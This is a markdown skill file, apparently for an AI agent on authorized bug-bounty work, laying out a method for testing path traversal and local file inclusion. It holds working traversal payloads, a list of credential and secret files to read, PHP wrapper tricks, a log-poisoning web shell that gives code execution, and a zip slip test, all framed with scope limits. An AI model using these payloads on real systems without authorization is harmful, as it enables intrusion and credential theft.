---
name: path-traversal
description: "Invoke this skill when the task is testing for path traversal, local file inclusion (LFI), and file disclosure vulnerabilities on an authorized target: parameters that accept file paths or names, template engines, log poisoning, zip/archive extraction endpoints, and any sink that opens a file based on user input. Bug bounty and authorized engagement use only."
---

# Path Traversal and Local File Inclusion (LFI)

Under an **authorized** engagement, find parameters and endpoints that allow reading arbitrary files on the server, disclosing sensitive configuration, credentials, or user data. The standing finding quality gates and the adversarial gate apply throughout. Proof uses the minimum file read necessary to demonstrate impact — read `/etc/passwd` or a known non-sensitive system file to confirm traversal, then escalate to a sensitivity-graded target file only if the program requires it.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Reading `/etc/passwd`, `/etc/hostname`, `/proc/version` to confirm traversal | Reading files containing real user PII, payment data, or private keys beyond the minimum proof |
| Reading application config files to demonstrate credential exposure (record as evidence, do not use credentials) | Using discovered credentials to authenticate to any system |
| Demonstrating LFI-to-RCE via log poisoning in a lab/staging instance the program covers | Log poisoning on production systems |
| Reading your own session's log entry to confirm log injection | Reading other users' data from logs or session stores |

Stop at the first file that proves the vulnerability class and its impact tier. Do not enumerate the filesystem for data collection.

## Phase 1: input surface mapping

Identify every parameter that could name or reference a file:

- [ ] URL path segments: `/download/invoice.pdf`, `/view/report`, `/static/<filename>`, `/template/<name>`.
- [ ] Query parameters: `?file=`, `?page=`, `?template=`, `?path=`, `?doc=`, `?lang=`, `?include=`, `?load=`, `?read=`, `?src=`, `?resource=`, `?theme=`.
- [ ] POST body fields in document/export/import endpoints.
- [ ] HTTP headers: `X-Filename`, `X-File-Path`, custom headers on download endpoints.
- [ ] Archive extraction endpoints (zip, tar): filenames inside the archive.
- [ ] Image/media processing: parameters that reference source files.
- [ ] Log viewer, config viewer, or admin file browser endpoints.

## Phase 2: traversal probe sequence

For each candidate parameter, attempt in order (stop at first successful read):

**Linux targets:**

```
../etc/passwd
../../etc/passwd
../../../etc/passwd
....//....//....//etc/passwd
..%2F..%2F..%2Fetc%2Fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd   (double URL-encode)
....\/....\/etc/passwd                (backslash mix)
/etc/passwd                           (absolute path, if no prefix is prepended)
php://filter/convert.base64-encode/resource=/etc/passwd   (PHP wrappers)
```

**Windows targets:**

```
..\windows\win.ini
..\..\windows\win.ini
..%5C..%5Cwindows%5Cwin.ini
%2e%2e%5c%2e%2e%5cwindows%5cwin.ini
C:\windows\win.ini
```

**Null byte (older PHP/C apps):**

```
../../../etc/passwd%00.jpg   (if the app appends an extension)
```

Confirm read by checking the response body for the file's known signature (`root:x:0:0` for `/etc/passwd`, `; for 16-bit` for `win.ini`).

## Phase 3: sensitivity escalation (after traversal is confirmed)

Once traversal is confirmed with a low-sensitivity file, test one higher-sensitivity target appropriate to the application stack. Stop after the first sensitive read that proves the impact tier:

| App stack | Target file | Sensitive data it contains |
|-----------|-------------|---------------------------|
| Any Linux | `/proc/self/environ` | Environment variables including secrets, DB passwords |
| Any Linux | `/proc/self/cmdline` | Process command line (may include connection strings) |
| Apache | `/etc/apache2/apache2.conf`, `.htpasswd` | Basic auth credentials |
| Nginx | `/etc/nginx/nginx.conf` | Upstream addresses, auth paths |
| PHP | `/var/www/html/config.php`, `wp-config.php` | DB credentials, secret keys |
| Node.js | `.env`, `config/production.json` | API keys, DB URLs |
| Python/Django | `settings.py`, `.env` | `SECRET_KEY`, DB credentials |
| Java/Spring | `application.properties`, `application.yml` | DB URL, passwords |
| Any | `/proc/self/fd/` listing | Open file descriptors (reveals log paths) |

Record the full response as evidence. Do not read more files than necessary to establish the impact tier.

## Phase 4: PHP-specific wrappers (if PHP is detected)

- [ ] `php://filter/convert.base64-encode/resource=index.php` — read PHP source to find further credentials or sinks.
- [ ] `php://filter/read=string.rot13/resource=/etc/passwd` — alternative encoding bypass.
- [ ] `php://input` — only relevant for RFI (out of scope for this skill).
- [ ] `data://text/plain;base64,<base64>` — only if the application evaluates the included content (LFI-to-code-execution path; confirm in lab only).
- [ ] `expect://id` — rarely enabled; test only if `allow_url_include` is suspected.
- [ ] `zip://` / `phar://` — if file upload exists, combine with upload skill; test zip slip separately.

## Phase 5: log poisoning (LFI-to-RCE path, lab/staging only)

Only attempt if the program's scope explicitly covers code execution and you are on a non-production instance:

1. Identify a readable log file: `/var/log/apache2/access.log`, `/var/log/nginx/access.log`, `/proc/self/fd/2` (stderr).
2. Inject a PHP payload into the User-Agent: `<?php system($_GET['cmd']); ?>`.
3. Include the log file via the LFI parameter: `?page=../../../var/log/apache2/access.log&cmd=id`.
4. If `id` output appears in the response: RCE is confirmed. Record and stop — do not run further commands.

## Phase 6: zip slip (archive extraction)

If the application accepts zip/tar archives:

1. Create a test archive containing a file with a traversal path: `../../../tmp/zipslip-test-<uuid>.txt`.
2. Upload and trigger extraction.
3. Check whether the file was written outside the intended extraction directory.
4. If confirmed: report with the traversal path and the written file path as evidence. Do not write to sensitive paths (web root, cron dirs, SSH authorized_keys).

## Tools

| Tool | Use | Notes |
|---|---|---|
| curl | Traversal probe replay | Always available |
| ffuf | Automated traversal payload fuzzing | Use `-w` with a traversal wordlist (SecLists `Fuzzing/LFI/`) |
| dotdotpwn | Traversal payload generation | Verify image availability |
| python3 | Zip slip archive creation | `zipfile` module, always available |
| burp intruder | Payload iteration (if Burp available) | Manual alternative: ffuf |

## Completion self-check

- [ ] Every file-referencing parameter from Phase 1 was tested.
- [ ] Traversal was confirmed with a low-sensitivity file before escalating.
- [ ] No more than one sensitive file was read per confirmed traversal path.
- [ ] Log poisoning was only attempted on non-production instances explicitly in scope.
- [ ] Zip slip test files had neutral names and were not written to sensitive paths.
- [ ] All evidence (request + response) was recorded and sensitive file contents are in the evidence attachment, not the finding summary.
